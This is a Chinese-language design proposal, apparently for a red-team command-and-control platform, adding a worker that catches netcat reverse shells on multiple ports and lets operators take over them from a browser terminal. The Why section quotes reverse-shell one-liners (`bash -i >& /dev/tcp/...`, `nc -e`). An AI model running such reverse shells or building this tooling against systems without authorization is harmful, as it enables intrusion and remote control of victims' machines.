# Proposal

## Why

红队行动中大量目标只能弹出裸 nc 反弹 shell（`bash -i >& /dev/tcp/...`、`nc -e` 等），当前平台没有对应节点类型：操作员只能在本机另开 netcat 手动接管，反弹主机不在节点台账、不在主机管理、没有备注与审计，也无法多人协作或事后追溯。不做的后果是 nc 反弹始终游离于平台之外，操作员需要在本机维护多份终端与手工记录，容易丢失会话与操作留痕。

## What Changes

- **新增 nc_worker 进程**（`cmd/nc_worker`，worker 类型 `nc`、规范标识 `nc/v1`）：部署时配置**多个裸 TCP 监听端口**（`shell_bind` + `shell_ports`），每个 accepted 连接登记为一条 nc 反弹主机；另有独立的操作员 HTTP/WS 数据面（默认 `:27005`，随机路由）与 gRPC 控制面（默认 `:7940`）。
- **新增 NcWorkerService**（`pkg/proto/ncworker.proto`）：`GetStatus` / `ListHosts` / `SetHostRemark` / `CloseHost` / `RemoveHost` / `CreateOperatorSession`。工作进程按需被 master 拨号；gRPC 沿用双令牌（access_key / rpc_token）。
- **主机记录与离线历史**：每个 TCP 连接生成一条不可变的 `nc_host` 记录（反弹 IP/端口、监听端口、上线时间、存活状态、备注）；断开后置离线并保留历史，同一 IP 重连创建新记录；进程重启把遗留在线记录置离线。
- **操作员终端直连**：master 校验控制台会话后向 nc 节点申请一次性短 TTL 操作员 token，浏览器凭 token 直连 nc 节点的 WebSocket 端点；字节流不经 master。单操作员占用，断开仅 detach、不杀反弹 shell；下线是显式的独立操作。
- **master 台账与 API**：`registry.KindNc`、Discover 探测顺序增加 NcWorkerService、`CallNc`/`ProbeNc`；新增 `/api/v1/c2/nc/{hosts,setremark,close,remove,session}` 五个控制台接口，并落 NC 审计动作。
- **前端**：主机管理改为「受控主机 / NC 反弹主机」双 Tab；NC 面板按节点下拉展示反弹 IP、监听端口、上线时间、备注、占用与状态，支持终端/下线/删除；新增 xterm 终端弹窗（无 resize、无魔法 `exit`，可选回车转 LF）；节点管理与仪表盘增加 NC 类型。
- **构建/文档**：build 脚本、Dockerfile/compose、deploy、mise、`.gitignore`/`.dockerignore`、`docs/rpc-spec.md`、`CLAUDE.md`、`openspec/config.yaml` 同步五进程架构。

**非破坏性**：不改后门协议、任务类型、路由下标、Beacons 模板树与 `pkg/routes/layout.go`；现有 http/pty/file 三类 worker 的调用模型与配置不变。

## Capabilities

### New Capabilities

- `nc-listener`: nc 监听器节点的多端口裸 TCP 接管、连接级主机记录与离线历史、备注、下线/删除、操作员一次性凭证与单占用、浏览器直连终端数据面、审计脱敏。

### Modified Capabilities

- `worker-registry`: 节点类型集合增加 `nc`；添加/发现/探活/列表/移除与 GetStatus 自述覆盖 nc_worker；无效自述类型、探测服务列表与启动密钥要求同步更新。
- `rpc-contract`: gRPC 服务由四套改为五套，新增 NcWorkerService 与 `nc/v1`；`meta_json` 增加 nc 的 `public_addr`/`route_path`/`shell_ports` 契约；任一服务不得代理他域职责。
- `console-webui`: 节点管理展示四类节点；主机管理新增 NC 反弹主机视图（节点下拉、列表字段、终端弹窗、下线/删除与响应式）。
- `auth-session`: 执行日志动作增加 NC 终端/备注/下线/删除；日志不得包含操作员 token、WS 地址或节点接入密钥。

## Impact

- **新进程/包**：`cmd/nc_worker`、`internal/ncworker/{localcfg,hub,rpcserver,server}`、`pkg/proto/ncworker.proto`（重新生成 pb）、`pkg/model/nc_host.go`。
- **master**：`internal/master/registry`（KindNc/Discover/CallNc/ProbeNc/FindByName/AddNode）、`internal/master/api/nc.go`（新）、`internal/master/api/host.go`（workerList/WorkerProbe）、`internal/master/console.go` 路由、`internal/master/api/dashboard.go`、`pkg/model/audit.go`。
- **协议面**：仅新增 worker 侧 gRPC 服务与 `WorkerKind.WORKER_NC=5`；**控制面 API[6]、数据面 RAPI[7]、任务类型和 Beacons 模板均不变**，因此没有后门模板同步改动。
- **数据库**：新增 `nc_worker.db`（`nc_host` + `system_log`）；master 台账复用 `worker` 表，无新表。
- **前端**：`web-client/src/views/host/index.vue`、新增 `views/host/NcHostPanel.vue` 与 `components/NcTerminalDialog.vue`、`api/nc.js`、`api/normalize.js`、`utils/format.js`、`store/index.js`、`views/worker/index.vue`、`views/dashboard/index.vue`。
- **构建/部署**：`build/scripts/{common,backend,package}.sh`、`build/docker/{Dockerfile,docker-compose.yml}`、`deploy/{start,Monitor}.sh`、`mise.toml`、`.gitignore`、`.dockerignore`。
- **文档**：`docs/rpc-spec.md`、`CLAUDE.md`、`openspec/config.yaml`、`build/README.md`、`README.md`、`web-client/README.md`。
- **风险边界**：裸 nc 监听端口本身无认证/加密，任何连接都会出现在列表；终端 token 走 WS 查询串，需短 TTL、单次使用并避免代理访问日志记录查询串。这些边界在 design 与 nc-listener 规格中明确。
